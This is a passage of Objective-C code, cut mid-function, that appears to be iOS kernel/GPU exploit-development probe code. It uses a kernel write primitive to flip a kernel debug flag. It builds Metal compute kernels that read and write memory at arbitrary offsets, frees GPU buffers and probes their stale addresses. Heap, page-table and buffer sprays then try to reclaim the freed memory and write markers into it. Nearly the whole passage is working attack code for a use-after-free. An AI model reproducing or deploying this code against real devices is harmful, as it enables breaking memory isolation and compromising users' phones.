            add([NSString stringWithFormat:@"sleepwatch: beat t=%llums samples=%llu powered=%u gate=%u active=%#x",
                 (unsigned long long)(now - t0), (unsigned long long)samples, lastP == 0xff ? 0u : lastP,
                 lastG == 0xff ? 0u : lastG, lastA == 0xff ? 0xffffffffu : lastA]);
            nextBeat = now + 5000;
        }
        usleep(4000);
    }
    if (bg != UIBackgroundTaskInvalid) {
        [[UIApplication sharedApplication] endBackgroundTask:bg];
    }
    add([NSString stringWithFormat:@"sleepwatch: done samples=%llu sawPowered=%llu sawActive=%llu", (unsigned long long)samples,
         (unsigned long long)sawP, (unsigned long long)sawA]);
}

static void ProbeRunStale(uint64_t slide, void (^add)(NSString*)) {
    uint64_t debugAddr = kProbeIOUATDebug + slide;
    uint64_t debugOld = 0;
    BOOL debugSet = NO;
    if (ProbeReadU64(debugAddr, &debugOld)) {
        uint64_t newWord = (debugOld & ~0xffffffffULL) | (uint64_t)((uint32_t)debugOld | 1u);
        if (krw_kwrite64(debugAddr, newWord) == KRWStatusOK) debugSet = YES;
    }
    add([NSString stringWithFormat:@"stale: iouat_debug logging=%d", debugSet]);
    @autoreleasepool {
        id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
        if (!dev) {
            add(@"stale: no Metal device");
            return;
        }
        id<MTLCommandQueue> q = [dev newCommandQueue];
        if (!q) {
            add(@"stale: no command queue");
            return;
        }
        NSString* src = @"#include <metal_stdlib>\nusing namespace metal;\n"
                         "kernel void touch(device uint *b [[buffer(0)]], constant uint &idx [[buffer(1)]], constant uint &val [[buffer(2)]]) { b[idx] = val; }\n"
                         "kernel void poke(device uint *b [[buffer(0)]], constant long &delta [[buffer(1)]], constant uint &val [[buffer(2)]], device uint *out [[buffer(3)]]) { device uint *p = (device uint *)((device char *)b + delta); *p = val; out[0] = *p; }\n"
                         "kernel void peek(device uint *b [[buffer(0)]], constant long &delta [[buffer(1)]], device uint *out [[buffer(2)]]) { device uint *p = (device uint *)((device char *)b + delta); out[0] = *p; }\n"
                         "kernel void dump16k(device uint *b [[buffer(0)]], constant long &delta [[buffer(1)]], device uint *out [[buffer(2)]]) { device uint *p = (device uint *)((device char *)b + delta); for (uint i = 0; i < 4096; ++i) out[i] = p[i]; }\n";
        NSError* err = nil;
        id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
        if (!lib) {
            add([NSString stringWithFormat:@"stale: library failed: %@", err.localizedDescription ?: @"?"]);
            return;
        }
        id<MTLFunction> touchFn = [lib newFunctionWithName:@"touch"];
        id<MTLFunction> pokeFn = [lib newFunctionWithName:@"poke"];
        id<MTLFunction> peekFn = [lib newFunctionWithName:@"peek"];
        id<MTLFunction> dumpFn = [lib newFunctionWithName:@"dump16k"];
        id<MTLComputePipelineState> touchPso = touchFn ? [dev newComputePipelineStateWithFunction:touchFn error:nil] : nil;
        id<MTLComputePipelineState> pokePso = pokeFn ? [dev newComputePipelineStateWithFunction:pokeFn error:nil] : nil;
        id<MTLComputePipelineState> peekPso = peekFn ? [dev newComputePipelineStateWithFunction:peekFn error:nil] : nil;
        id<MTLComputePipelineState> dumpPso = dumpFn ? [dev newComputePipelineStateWithFunction:dumpFn error:nil] : nil;
        if (!touchPso || !pokePso || !peekPso || !dumpPso) {
            add(@"stale: pipeline creation failed");
            return;
        }
        id<MTLBuffer> keeper = [dev newBufferWithLength:0x4000 options:MTLResourceStorageModeShared];
        id<MTLBuffer> outBuf = [dev newBufferWithLength:0x4000 options:MTLResourceStorageModeShared];
        if (!keeper || !outBuf) {
            add(@"stale: keeper alloc failed");
            return;
        }
        keeper.label = @"keeper";
        outBuf.label = @"out";
        if (keeper.contents) {
            ((uint32_t*)keeper.contents)[0] = 0xAAAAAAAAu;
            ((uint32_t*)keeper.contents)[1] = 0xBBBBBBBBu;
        }
        uint64_t keeperAddr = (uint64_t)keeper.gpuAddress;
        add([NSString stringWithFormat:@"stale: keeper gpu=%#llx out gpu=%#llx", (unsigned long long)keeperAddr,
             (unsigned long long)outBuf.gpuAddress]);

        uint64_t victimAddr = 0;
        BOOL touched = NO;
        @autoreleasepool {
            id<MTLBuffer> victim = [dev newBufferWithLength:0x4000 options:MTLResourceStorageModeShared];
            victimAddr = (uint64_t)victim.gpuAddress;
            add([NSString stringWithFormat:@"stale: victim gpu=%#llx contents=%p", (unsigned long long)victimAddr, victim.contents]);
            if (victim && victim.contents) {
                ((uint32_t*)victim.contents)[0] = 0x12345678u;
                ((uint32_t*)victim.contents)[1] = 0x87654321u;
                uint32_t idx = 0, val = 0x11111111u;
                id<MTLCommandBuffer> cb = [q commandBuffer];
                id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];
                [enc setComputePipelineState:touchPso];
                [enc setBuffer:victim offset:0 atIndex:0];
                [enc setBytes:&idx length:sizeof(idx) atIndex:1];
                [enc setBytes:&val length:sizeof(val) atIndex:2];
                [enc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
                [enc endEncoding];
                [cb commit];
                [cb waitUntilCompleted];
                touched = (((const uint32_t*)victim.contents)[0] == 0x11111111u);
                add([NSString stringWithFormat:@"stale: GPU touch victim status=%ld cpu_sees=%#x", (long)cb.status,
                     ((const uint32_t*)victim.contents)[0]]);
            }
        }
        add([NSString stringWithFormat:@"stale: victim released touched=%d", touched]);
        /* Give the driver a moment to tear down the mapping/free the pages. */
        for (int i = 0; i < 3; ++i) {
            id<MTLCommandBuffer> cb = [q commandBuffer];
            [cb commit];
            [cb waitUntilCompleted];
        }
        usleep(300 * 1000);

        long delta = (long)(victimAddr - keeperAddr);

        /* Phase 1: touch the released GVA (expect stale TLB hit / still-mapped page). */
        uint32_t marker = 0xC0FFEE01u;
        {
            id<MTLCommandBuffer> pcb = [q commandBuffer];
            id<MTLComputeCommandEncoder> penc = [pcb computeCommandEncoder];
            [penc setComputePipelineState:pokePso];
            [penc setBuffer:keeper offset:0 atIndex:0];
            [penc setBytes:&delta length:sizeof(delta) atIndex:1];
            [penc setBytes:&marker length:sizeof(marker) atIndex:2];
            [penc setBuffer:outBuf offset:0 atIndex:3];
            [penc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
            [penc endEncoding];
            [pcb commit];
            [pcb waitUntilCompleted];
            add([NSString stringWithFormat:@"stale: phase1 poke released-GVA status=%ld out=%#x", (long)pcb.status,
                 ((const uint32_t*)outBuf.contents)[0]]);
        }

        /* Dump the whole 16 KiB page behind the released GVA and summarize non-zero words. */
        void (^dumpStaleAt)(NSString*, long) = ^(NSString* tag, long dd) {
            id<MTLCommandBuffer> dcb = [q commandBuffer];
            id<MTLComputeCommandEncoder> denc = [dcb computeCommandEncoder];
            [denc setComputePipelineState:dumpPso];
            [denc setBuffer:keeper offset:0 atIndex:0];
            [denc setBytes:&dd length:sizeof(dd) atIndex:1];
            [denc setBuffer:outBuf offset:0 atIndex:2];
            [denc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
            [denc endEncoding];
            [dcb commit];
            [dcb waitUntilCompleted];
            const uint32_t* w = (const uint32_t*)outBuf.contents;
            int nz = 0;
            NSMutableString* first = [NSMutableString string];
            for (int i = 0; i < 4096; ++i) {
                if (w[i]) {
                    if (nz < 8) [first appendFormat:@"[%d]=%08x ", i, w[i]];
                    nz++;
                }
            }
            add([NSString stringWithFormat:@"stale: dump %@ status=%ld nz=%d %@", tag, (long)dcb.status, nz, first]);
        };
        dumpStaleAt(@"keeper-self", 0);
        dumpStaleAt(@"after-release", delta);

        /* Phase 2: allocate anonymous user pages (no new MTLBuffers => victim GVA is not remapped). */
        enum { kUserPages = 512 };
        const size_t pageSize = 0x4000;
        uint8_t* userRegion = mmap(NULL, (size_t)kUserPages * pageSize, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
        if (userRegion == MAP_FAILED) {
            add(@"stale: mmap failed");
        } else {
            for (int i = 0; i < kUserPages; ++i) {
                uint8_t* pg = userRegion + (size_t)i * pageSize;
                memset(pg, 0x44, pageSize);
                ((uint32_t*)pg)[0] = 0x44440000u + (uint32_t)i;
            }
            add([NSString stringWithFormat:@"stale: user pages=%d mmap=%p filled", kUserPages, userRegion]);
            dumpStaleAt(@"after-512-user-pages", delta);

            /* Phase 2b: force page-table page allocations with a big sparse mapping + touches. */
            size_t bigSize = 64u * 1024u * 1024u;
            uint8_t* big = mmap(NULL, bigSize, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
            if (big != MAP_FAILED) {
                for (size_t off = 0; off < bigSize; off += 32u * 1024u * 1024u) big[off] = 0x55;
                big[bigSize - 1] = 0x55;
                add([NSString stringWithFormat:@"stale: big mmap=%p size=%zu touched", big, bigSize]);
                dumpStaleAt(@"after-big-mmap", delta);
            }
            /* Phase 2c: more user pages with second mmap. */
            uint8_t* region2 = mmap(NULL, 1024u * 0x4000u, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
            if (region2 != MAP_FAILED) {
                for (int i = 0; i < 1024; ++i) region2[(size_t)i * 0x4000u] = 0x66;
                add([NSString stringWithFormat:@"stale: region2 mmap=%p 1024 pages touched", region2]);
                dumpStaleAt(@"after-region2", delta);
            }
        }
    }
    if (debugSet) {
        krw_kwrite64(debugAddr, debugOld);
        uint64_t check = 0;
        ProbeReadU64(debugAddr, &check);
        add([NSString stringWithFormat:@"stale: iouat_debug restored=%#llx", (unsigned long long)check]);
    }
}

static void ProbeRunRace(uint64_t slide, void (^add)(NSString*)) {
    (void)slide;
    @autoreleasepool {
        id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
        id<MTLCommandQueue> q = dev ? [dev newCommandQueue] : nil;
        if (!dev || !q) {
            add(@"race: no Metal");
            return;
        }
        NSString* src = @"#include <metal_stdlib>\nusing namespace metal;\n"
                         "kernel void touch(device uint *b [[buffer(0)]], constant uint &idx [[buffer(1)]], constant uint &val [[buffer(2)]]) { b[idx] = val; }\n"
                         "kernel void peek(device uint *b [[buffer(0)]], constant long &delta [[buffer(1)]], device uint *out [[buffer(2)]]) { device uint *p = (device uint *)((device char *)b + delta); out[0] = *p; }\n"
                         "kernel void poke(device uint *b [[buffer(0)]], constant long &delta [[buffer(1)]], constant uint &val [[buffer(2)]], device uint *out [[buffer(3)]]) { device uint *p = (device uint *)((device char *)b + delta); *p = val; out[0] = *p; }\n";
        NSError* err = nil;
        id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
        id<MTLComputePipelineState> touchPso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"touch"] error:nil] : nil;
        id<MTLComputePipelineState> peekPso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"peek"] error:nil] : nil;
        id<MTLComputePipelineState> pokePso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"poke"] error:nil] : nil;
        if (!touchPso || !peekPso || !pokePso) {
            add(@"race: pipeline fail");
            return;
        }
        id<MTLBuffer> keeper = [dev newBufferWithLength:0x4000 options:MTLResourceStorageModeShared];
        id<MTLBuffer> outBuf = [dev newBufferWithLength:0x4000 options:MTLResourceStorageModeShared];
        ((uint32_t*)keeper.contents)[0] = 0xAAAAAAAAu;
        uint64_t keeperAddr = (uint64_t)keeper.gpuAddress;
        add([NSString stringWithFormat:@"race: keeper gpu=%#llx", (unsigned long long)keeperAddr]);

        /* Use a fresh command queue per trial? Keep one. Vary delay after victim release. */
        static const int delays[] = {0, 0, 50, 200, 1000, 5000, 20000, 100000};
        int nd = (int)(sizeof(delays) / sizeof(delays[0]));
        int staleHits = 0;
        for (int trial = 0; trial < 32; ++trial) {
            int delay = delays[trial % nd];
            uint64_t victimAddr = 0;
            BOOL touched = NO;
            @autoreleasepool {
                id<MTLBuffer> victim = [dev newBufferWithLength:0x4000 options:MTLResourceStorageModeShared];
                victimAddr = (uint64_t)victim.gpuAddress;
                if (victim && victim.contents) {
                    ((uint32_t*)victim.contents)[0] = 0x12345678u;
                    uint32_t idx = 0, val = 0x11111111u;
                    id<MTLCommandBuffer> cb = [q commandBuffer];
                    id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];
                    [enc setComputePipelineState:touchPso];
                    [enc setBuffer:victim offset:0 atIndex:0];
                    [enc setBytes:&idx length:sizeof(idx) atIndex:1];
                    [enc setBytes:&val length:sizeof(val) atIndex:2];
                    [enc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
                    [enc endEncoding];
                    [cb commit];
                    [cb waitUntilCompleted];
                    touched = (((uint32_t*)victim.contents)[0] == 0x11111111u);
                }
            }
            if (!touched) {
                add([NSString stringWithFormat:@"race: trial=%d touch-fail", trial]);
                continue;
            }
            if (delay > 0) usleep((useconds_t)delay);
            long delta = (long)(victimAddr - keeperAddr);
            id<MTLCommandBuffer> rcb = [q commandBuffer];
            id<MTLComputeCommandEncoder> renc = [rcb computeCommandEncoder];
            [renc setComputePipelineState:peekPso];
            [renc setBuffer:keeper offset:0 atIndex:0];
            [renc setBytes:&delta length:sizeof(delta) atIndex:1];
            [renc setBuffer:outBuf offset:0 atIndex:2];
            [renc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
            [renc endEncoding];
            [rcb commit];
            [rcb waitUntilCompleted];
            uint32_t peekVal = ((const uint32_t*)outBuf.contents)[0];
            if (peekVal == 0x11111111u) staleHits++;
            add([NSString stringWithFormat:@"race: trial=%d delay=%dus victim=%#llx peek=%#x status=%ld", trial, delay,
                 (unsigned long long)victimAddr, peekVal, (long)rcb.status]);
        }
        add([NSString stringWithFormat:@"race: done staleHits=%d", staleHits]);
    }
}

static void ProbeRunReuse(uint64_t slide, void (^add)(NSString*)) {
    (void)slide;
    @autoreleasepool {
        id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
        id<MTLCommandQueue> q = dev ? [dev newCommandQueue] : nil;
        if (!dev || !q) {
            add(@"reuse: no Metal");
            return;
        }
        NSString* src = @"#include <metal_stdlib>\nusing namespace metal;\n"
                         "kernel void touch(device uint *b [[buffer(0)]], constant uint &idx [[buffer(1)]], constant uint &val [[buffer(2)]]) { b[idx] = val; }\n"
                         "kernel void peek(device uint *b [[buffer(0)]], constant long &delta [[buffer(1)]], device uint *out [[buffer(2)]]) { device uint *p = (device uint *)((device char *)b + delta); out[0] = *p; }\n"
                         "kernel void poke(device uint *b [[buffer(0)]], constant long &delta [[buffer(1)]], constant uint &val [[buffer(2)]], device uint *out [[buffer(3)]]) { device uint *p = (device uint *)((device char *)b + delta); *p = val; out[0] = *p; }\n";
        NSError* err = nil;
        id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
        id<MTLComputePipelineState> touchPso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"touch"] error:nil] : nil;
        id<MTLComputePipelineState> peekPso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"peek"] error:nil] : nil;
        id<MTLComputePipelineState> pokePso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"poke"] error:nil] : nil;
        if (!touchPso || !peekPso || !pokePso) {
            add(@"reuse: pipeline fail");
            return;
        }
        id<MTLBuffer> keeper = [dev newBufferWithLength:0x4000 options:MTLResourceStorageModeShared];
        id<MTLBuffer> outBuf = [dev newBufferWithLength:0x4000 options:MTLResourceStorageModeShared];
        uint64_t keeperAddr = (uint64_t)keeper.gpuAddress;
        add([NSString stringWithFormat:@"reuse: keeper gpu=%#llx", (unsigned long long)keeperAddr]);
        int reuseHits = 0, pteHits = 0;

        for (int trial = 0; trial < 16; ++trial) {
            uint64_t victimAddr = 0;
            BOOL touched = NO;
            @autoreleasepool {
                id<MTLBuffer> victim = [dev newBufferWithLength:0x4000 options:MTLResourceStorageModeShared];
                victimAddr = (uint64_t)victim.gpuAddress;
                if (victim && victim.contents) {
                    ((uint32_t*)victim.contents)[0] = 0x12345678u;
                    uint32_t idx = 0, val = 0x11111111u;
                    id<MTLCommandBuffer> cb = [q commandBuffer];
                    id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];
                    [enc setComputePipelineState:touchPso];
                    [enc setBuffer:victim offset:0 atIndex:0];
                    [enc setBytes:&idx length:sizeof(idx) atIndex:1];
                    [enc setBytes:&val length:sizeof(val) atIndex:2];
                    [enc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
                    [enc endEncoding];
                    [cb commit];
                    [cb waitUntilCompleted];
                    touched = (((uint32_t*)victim.contents)[0] == 0x11111111u);
                }
            }
            if (!touched) {
                add([NSString stringWithFormat:@"reuse: trial=%d touch-fail", trial]);
                continue;
            }
            long delta = (long)(victimAddr - keeperAddr);
            if ((trial % 2) == 0) {
                /* Even trials: user-page spray. */
                enum { kPages = 512 };
                uint8_t* reg = mmap(NULL, (size_t)kPages * 0x4000u, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
                if (reg == MAP_FAILED) { add(@"reuse: mmap fail"); continue; }
                for (int i = 0; i < kPages; ++i) {
                    uint8_t* pg = reg + (size_t)i * 0x4000u;
                    memset(pg, 0x44, 0x4000);
                    ((uint32_t*)pg)[0] = 0x44440000u + (uint32_t)i;
                }
                id<MTLCommandBuffer> rcb = [q commandBuffer];
                id<MTLComputeCommandEncoder> renc = [rcb computeCommandEncoder];
                [renc setComputePipelineState:peekPso];
                [renc setBuffer:keeper offset:0 atIndex:0];
                [renc setBytes:&delta length:sizeof(delta) atIndex:1];
                [renc setBuffer:outBuf offset:0 atIndex:2];
                [renc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
                [renc endEncoding];
                [rcb commit];
                [rcb waitUntilCompleted];
                uint32_t peekVal = ((const uint32_t*)outBuf.contents)[0];
                int isUser = (peekVal >= 0x44440000u && peekVal < 0x44440000u + (uint32_t)kPages);
                if (isUser) reuseHits++;
                add([NSString stringWithFormat:@"reuse: trial=%d user-spray victim=%#llx peek=%#x user=%d status=%ld", trial,
                     (unsigned long long)victimAddr, peekVal, isUser, (long)rcb.status]);
                if (isUser) {
                    int idx = (int)(peekVal - 0x44440000u);
                    uint32_t marker = 0xC0FFEE04u;
                    id<MTLCommandBuffer> pcb = [q commandBuffer];
                    id<MTLComputeCommandEncoder> penc = [pcb computeCommandEncoder];
                    [penc setComputePipelineState:pokePso];
                    [penc setBuffer:keeper offset:0 atIndex:0];
                    [penc setBytes:&delta length:sizeof(delta) atIndex:1];
                    [penc setBytes:&marker length:sizeof(marker) atIndex:2];
                    [penc setBuffer:outBuf offset:0 atIndex:3];
                    [penc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
                    [penc endEncoding];
                    [pcb commit];
                    [pcb waitUntilCompleted];
                    uint32_t after = ((uint32_t*)(reg + (size_t)idx * 0x4000u))[0];
                    add([NSString stringWithFormat:@"reuse: trial=%d POUNCE user page[%d] now=%#x out=%#x status=%ld", trial, idx, after,
                         ((const uint32_t*)outBuf.contents)[0], (long)pcb.status]);
                }
                munmap(reg, (size_t)kPages * 0x4000u);
            } else {
                /* Odd trials: page-table spray via sparse big mapping. */
                size_t bigSize = 128u * 1024u * 1024u;
                uint8_t* big = mmap(NULL, bigSize, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
                if (big == MAP_FAILED) { add(@"reuse: big mmap fail"); continue; }
                for (size_t off = 0; off < bigSize; off += 32u * 1024u * 1024u) big[off] = 0x55;
                big[bigSize - 1] = 0x55;
                id<MTLCommandBuffer> rcb = [q commandBuffer];
                id<MTLComputeCommandEncoder> renc = [rcb computeCommandEncoder];
                [renc setComputePipelineState:peekPso];
                [renc setBuffer:keeper offset:0 atIndex:0];
                [renc setBytes:&delta length:sizeof(delta) atIndex:1];
                [renc setBuffer:outBuf offset:0 atIndex:2];
                [renc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
                [renc endEncoding];
                [rcb commit];
                [rcb waitUntilCompleted];
                uint32_t peekVal = ((const uint32_t*)outBuf.contents)[0];
                int looksPte = (peekVal != 0 && peekVal != 0x11111111u);
                if (looksPte) pteHits++;
                add([NSString stringWithFormat:@"reuse: trial=%d pte-spray victim=%#llx peek=%#x pteish=%d status=%ld", trial,
                     (unsigned long long)victimAddr, peekVal, looksPte, (long)rcb.status]);
                munmap(big, bigSize);
            }
        }
        add([NSString stringWithFormat:@"reuse: done userHits=%d pteHits=%d", reuseHits, pteHits]);
    }
}

static void ProbeRunReclaim(uint64_t slide, void (^add)(NSString*)) {
    (void)slide;
    @autoreleasepool {
        id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
        id<MTLCommandQueue> q = dev ? [dev newCommandQueue] : nil;
        if (!dev || !q) {
            add(@"reclaim: no Metal");
            return;
        }
        NSString* src = @"#include <metal_stdlib>\nusing namespace metal;\n"
                         "kernel void touch(device uint *b [[buffer(0)]], constant uint &idx [[buffer(1)]], constant uint &val [[buffer(2)]]) { b[idx] = val; }\n"
                         "kernel void peek(device uint *b [[buffer(0)]], constant long &delta [[buffer(1)]], device uint *out [[buffer(2)]]) { device uint *p = (device uint *)((device char *)b + delta); out[0] = *p; }\n"
                         "kernel void poke(device uint *b [[buffer(0)]], constant long &delta [[buffer(1)]], constant uint &val [[buffer(2)]], device uint *out [[buffer(3)]]) { device uint *p = (device uint *)((device char *)b + delta); *p = val; out[0] = *p; }\n";
        NSError* err = nil;
        id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
        id<MTLComputePipelineState> touchPso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"touch"] error:nil] : nil;
        id<MTLComputePipelineState> peekPso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"peek"] error:nil] : nil;
        id<MTLComputePipelineState> pokePso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"poke"] error:nil] : nil;
        if (!touchPso || !peekPso || !pokePso) {
            add(@"reclaim: pipeline fail");
            return;
        }
        id<MTLBuffer> keeper = [dev newBufferWithLength:0x4000 options:MTLResourceStorageModeShared];
        id<MTLBuffer> outBuf = [dev newBufferWithLength:0x4000 options:MTLResourceStorageModeShared];
        uint64_t keeperAddr = (uint64_t)keeper.gpuAddress;
        add([NSString stringWithFormat:@"reclaim: keeper gpu=%#llx", (unsigned long long)keeperAddr]);
        static const NSUInteger sizes[] = {0x1000, 0x2000, 0x8000, 0x10000, 0x20000, 0x40000,
                                           0x80000, 0x100000, 0x6000, 0x18000, 0x30000, 0x1000};
        int nsizes = (int)(sizeof(sizes) / sizeof(sizes[0]));
        int hits = 0;
        for (int trial = 0; trial < 12; ++trial) {
            uint64_t victimAddr = 0;
            BOOL touched = NO;
            @autoreleasepool {
                id<MTLBuffer> victim = [dev newBufferWithLength:0x4000 options:MTLResourceStorageModeShared];
                victimAddr = (uint64_t)victim.gpuAddress;
                if (victim && victim.contents) {
                    ((uint32_t*)victim.contents)[0] = 0x12345678u;
                    uint32_t idx = 0, val = 0x11111111u;
                    id<MTLCommandBuffer> cb = [q commandBuffer];
                    id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];
                    [enc setComputePipelineState:touchPso];
                    [enc setBuffer:victim offset:0 atIndex:0];
                    [enc setBytes:&idx length:sizeof(idx) atIndex:1];
                    [enc setBytes:&val length:sizeof(val) atIndex:2];
                    [enc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
                    [enc endEncoding];
                    [cb commit];
                    [cb waitUntilCompleted];
                    touched = (((uint32_t*)victim.contents)[0] == 0x11111111u);
                }
            }
            if (!touched) {
                add([NSString stringWithFormat:@"reclaim: trial=%d touch-fail", trial]);
                continue;
            }
            long delta = (long)(victimAddr - keeperAddr);
            @autoreleasepool {
                NSMutableArray<id<MTLBuffer>>* objs = [NSMutableArray array];
                NSMutableString* gvas = [NSMutableString string];
                for (int si = 0; si < nsizes; ++si) {
                    id<MTLBuffer> b = [dev newBufferWithLength:sizes[si] options:MTLResourceStorageModeShared];
                    if (!b || !b.contents) continue;
                    size_t fill = sizes[si] < 0x1000 ? sizes[si] : 0x1000;
                    memset(b.contents, 0x55, fill);
                    ((uint32_t*)b.contents)[0] = 0x55550000u + (uint32_t)objs.count;
                    if (objs.count < 4) [gvas appendFormat:@"%#llx(%#lx) ", (unsigned long long)b.gpuAddress, (unsigned long)sizes[si]];
                    [objs addObject:b];
                }
                id<MTLCommandBuffer> rcb = [q commandBuffer];
                id<MTLComputeCommandEncoder> renc = [rcb computeCommandEncoder];
                [renc setComputePipelineState:peekPso];
                [renc setBuffer:keeper offset:0 atIndex:0];
                [renc setBytes:&delta length:sizeof(delta) atIndex:1];
                [renc setBuffer:outBuf offset:0 atIndex:2];
                [renc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
                [renc endEncoding];
                [rcb commit];
                [rcb waitUntilCompleted];
                uint32_t peekVal = ((const uint32_t*)outBuf.contents)[0];
                int match = -1;
                if (peekVal >= 0x55550000u && peekVal < 0x55550000u + (uint32_t)objs.count) match = (int)(peekVal - 0x55550000u);
                if (match >= 0) hits++;
                add([NSString stringWithFormat:@"reclaim: trial=%d n=%lu peek=%#x match=%d gvas=%@status=%ld", trial,
                     (unsigned long)objs.count, peekVal, match, gvas, (long)rcb.status]);
                if (match >= 0) {
                    uint32_t marker = 0xC0FFEE05u;
                    id<MTLCommandBuffer> pcb = [q commandBuffer];
                    id<MTLComputeCommandEncoder> penc = [pcb computeCommandEncoder];
                    [penc setComputePipelineState:pokePso];
                    [penc setBuffer:keeper offset:0 atIndex:0];
                    [penc setBytes:&delta length:sizeof(delta) atIndex:1];
                    [penc setBytes:&marker length:sizeof(marker) atIndex:2];
                    [penc setBuffer:outBuf offset:0 atIndex:3];
                    [penc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
                    [penc endEncoding];
                    [pcb commit];
                    [pcb waitUntilCompleted];
                    id<MTLBuffer> hit = objs[(NSUInteger)match];
                    add([NSString stringWithFormat:@"reclaim: trial=%d HIT obj[%d] size=%#lx after-poke=%#x out=%#x status=%ld", trial, match,
                         (unsigned long)sizes[match % nsizes], ((const uint32_t*)hit.contents)[0],
                         ((const uint32_t*)outBuf.contents)[0], (long)pcb.status]);
                }
            }
        }
        add([NSString stringWithFormat:@"reclaim: done hits=%d", hits]);
    }
}

static void ProbeRunPte(uint64_t slide, void (^add)(NSString*)) {
    (void)slide;
    @autoreleasepool {
        id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
        id<MTLCommandQueue> q = dev ? [dev newCommandQueue] : nil;
        if (!dev || !q) {
            add(@"pte: no Metal");
            return;
        }
        NSString* src = @"#include <metal_stdlib>\nusing namespace metal;\n"
                         "kernel void touch(device uint *b [[buffer(0)]], constant uint &idx [[buffer(1)]], constant uint &val [[buffer(2)]]) { b[idx] = val; }\n"
                         "kernel void peek(device uint *b [[buffer(0)]], constant long &delta [[buffer(1)]], device uint *out [[buffer(2)]]) { device uint *p = (device uint *)((device char *)b + delta); out[0] = *p; }\n"
                         "kernel void dump16k(device uint *b [[buffer(0)]], constant long &delta [[buffer(1)]], device uint *out [[buffer(2)]]) { device uint *p = (device uint *)((device char *)b + delta); for (uint i = 0; i < 4096; ++i) out[i] = p[i]; }\n";
        NSError* err = nil;
        id<MTLLibrary> lib = [dev newLibraryWithSource:src options:nil error:&err];
        id<MTLComputePipelineState> touchPso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"touch"] error:nil] : nil;
        id<MTLComputePipelineState> peekPso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"peek"] error:nil] : nil;
        id<MTLComputePipelineState> dumpPso = lib ? [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"dump16k"] error:nil] : nil;
        if (!touchPso || !peekPso || !dumpPso) {
            add(@"pte: pipeline fail");
            return;
        }
        id<MTLBuffer> keeper = [dev newBufferWithLength:0x4000 options:MTLResourceStorageModeShared];
        id<MTLBuffer> outBuf = [dev newBufferWithLength:0x4000 options:MTLResourceStorageModeShared];
        uint64_t keeperAddr = (uint64_t)keeper.gpuAddress;
        add([NSString stringWithFormat:@"pte: keeper gpu=%#llx", (unsigned long long)keeperAddr]);
        for (int trial = 0; trial < 8; ++trial) {
            uint64_t victimAddr = 0;
            BOOL touched = NO;
            @autoreleasepool {
                id<MTLBuffer> victim = [dev newBufferWithLength:0x4000 options:MTLResourceStorageModeShared];
                victimAddr = (uint64_t)victim.gpuAddress;
                if (victim && victim.contents) {
                    ((uint32_t*)victim.contents)[0] = 0x12345678u;
                    uint32_t idx = 0, val = 0x11111111u;
                    id<MTLCommandBuffer> cb = [q commandBuffer];
                    id<MTLComputeCommandEncoder> enc = [cb computeCommandEncoder];
                    [enc setComputePipelineState:touchPso];
                    [enc setBuffer:victim offset:0 atIndex:0];
                    [enc setBytes:&idx length:sizeof(idx) atIndex:1];
                    [enc setBytes:&val length:sizeof(val) atIndex:2];
                    [enc dispatchThreadgroups:MTLSizeMake(1, 1, 1) threadsPerThreadgroup:MTLSizeMake(1, 1, 1)];
                    [enc endEncoding];
                    [cb commit];
                    [cb waitUntilCompleted];
